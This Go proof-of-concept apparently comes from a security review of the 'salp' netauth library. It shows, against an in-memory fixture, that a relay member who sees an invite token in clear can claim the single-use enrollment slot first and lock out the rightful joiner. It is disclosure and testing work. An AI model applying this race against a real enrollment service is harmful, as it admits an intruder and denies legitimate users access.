// PoC3: Invite-token slot hijack through a malicious relay member.
// The INV3 bearer Token travels in clear through the join relay (PoC2). The
// enrollment service binds slots per DEVICE key, not per invite-holder
// identity, so a relay member who learns the token can present it FIRST with
// their own device key and consume the single-use slot; the legitimate joiner
// then gets invite_exhausted.
package main

import (
	"crypto/ecdh"
	"crypto/ed25519"
	"crypto/mlkem"
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"net/http"
	"os"
	"time"

	"github.com/w3743/salp/pkg/netauth"
)

func b64(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func main() {
	fail := 0
	report := func(name string, ok bool, detail string) {
		status := "OK  "
		if !ok {
			status = "FAIL"
			fail++
		}
		fmt.Printf("[%s] %s: %s\n", status, name, detail)
	}

	const now = int64(1800000000)

	// --- single-root synthetic network (mirrors verify_test.go fixture) ---
	dk, _ := mlkem.GenerateKey768()
	dhPriv, _ := ecdh.X25519().GenerateKey(rand.Reader)
	rootPub, rootPriv, _ := ed25519.GenerateKey(rand.Reader)
	sp := netauth.SegmentPublic{
		Version: 2, SignPubB64: b64(rootPub),
		KEMEncapB64: b64(dk.EncapsulationKey().Bytes()),
		DHPubB64:    b64(dhPriv.PublicKey().Bytes()),
	}
	segStr, err := netauth.EncodeSegmentPub(sp)
	if err != nil {
		panic(err)
	}
	netID, err := netauth.NetworkIDFromSegmentPub(segStr)
	if err != nil {
		panic(err)
	}

	svcPubB, svcPrivB, _ := ed25519.GenerateKey(rand.Reader)
	svcPub := b64(svcPubB)

	esg := netauth.EnrollmentServiceGrant{
		Version: netauth.EnrollGrantVersion, GrantID: "esg0123456789abcdef0123456789ab",
		NetworkID: netID, ServiceSignPub: svcPub, AllowedRole: string(netauth.PrincipalMember),
		GrantSeq: 1, IssuedAt: now - 60, NotBefore: now - 60, ExpiresAt: now + 86400,
		IssuerRootPub: b64(rootPub),
	}
	esg.RootSigB64 = b64(ed25519.Sign(rootPriv, netauth.CanonicalEnrollGrantBytes(esg)))
	esg.RootCosigs = []netauth.RootCosig{{SignerPubB64: b64(rootPub), SigB64: esg.RootSigB64}}

	rev := netauth.AdminRevocationList{
		Version: netauth.AdminRevocationVersion, NetworkID: netID, RevocationSeq: 1,
		UpdatedAt: now - 30, ExpiresAt: now + 3600,
	}
	rev.RootSigB64 = b64(ed25519.Sign(rootPriv, netauth.CanonicalAdminRevocationBytes(rev)))
	rev.RootCosigs = []netauth.RootCosig{{SignerPubB64: b64(rootPub), SigB64: rev.RootSigB64}}

	svc, err := netauth.NewEnrollService(netauth.EnrollServiceConfig{
		Network:         netauth.TrustedNetwork{NetworkID: netID, SegmentPub: segStr, DisplayName: "alpha-net"},
		ServiceSignPub:  svcPub,
		ServiceSignPriv: b64(svcPrivB),
		Grant:           esg,
		Revocation:      &rev,
	})
	if err != nil {
		panic(err)
	}

	tok := "secret-bearer-token-value-123456"
	inv := netauth.JoinInvite{
		Version: netauth.JoinInviteVersion, InviteID: "inv-001", NetworkID: netID,
		NetworkName: "alpha-net", SegmentPub: segStr, Role: string(netauth.PrincipalMember),
		ServiceSignPub: svcPub, Token: tok, TokenHash: netauth.HashInviteToken(tok),
		MaxUses:  1, // single-use invite (the default semantics)
		IssuedAt: now - 30, ExpiresAt: now + 600,
	}
	inv.RootSigB64 = b64(ed25519.Sign(rootPriv, netauth.CanonicalJoinInviteBytes(inv)))
	inv.RootCosigs = []netauth.RootCosig{{SignerPubB64: b64(rootPub), SigB64: inv.RootSigB64}}
	if err := svc.RegisterInvite(netauth.EnrollInviteRecord{
		InviteID: inv.InviteID, NetworkID: inv.NetworkID, TokenHash: inv.TokenHash,
		MaxUses: inv.MaxUses, IssuedAt: inv.IssuedAt, ExpiresAt: inv.ExpiresAt,
	}); err != nil {
		panic(err)
	}

	// Malicious relay member: knows the token (clear through the relay) and
	// races the legitimate joiner to the service with their OWN device key.
	join := func(name string, ts int64) (int, *netauth.EnrollError) {
		devPub, devPriv, _ := ed25519.GenerateKey(rand.Reader)
		req := netauth.EnrollJoinRequest{
			Version: 1, InviteID: inv.InviteID, NetworkID: inv.NetworkID,
			Token: tok, TokenHash: inv.TokenHash,
			DeviceSignPub: b64(devPub), DeviceKEMPub: "kem-x", DeviceDHPub: "dh-x",
			Alias: name, Timestamp: ts, Nonce: b64([]byte(name)),
		}
		req.DeviceSigB64, _ = netauth.SignDeviceOperation(b64(devPriv), netauth.EnrollJoinDomain, netauth.CanonicalEnrollRequestBytes(req))
		code, resp, eErr := svc.HandleJoin(req, now)
		_ = resp
		return code, eErr
	}

	// Attacker (relay member) presents first.
	codeA, errA := join("malicious-relay-member", now)
	report("attacker consumes the single-use slot first",
		codeA == http.StatusOK && errA == nil, fmt.Sprintf("code=%d err=%v", codeA, errA))

	// Legitimate joiner arrives second.
	codeB, errB := join("legitimate-joiner", now+1)
	report("legitimate joiner gets invite_exhausted",
		codeB == http.StatusConflict && errB != nil && errB.Code == "invite_exhausted",
		fmt.Sprintf("code=%d err=%v", codeB, errB))

	// Time does not heal it: the slot is permanently consumed by the attacker.
	_, errC := join("legitimate-joiner-retry", now+2)
	report("retry still exhausted", errC != nil && errC.Code == "invite_exhausted", fmt.Sprintf("err=%v", errC))

	_ = time.Now
	if fail > 0 {
		os.Exit(1)
	}
}
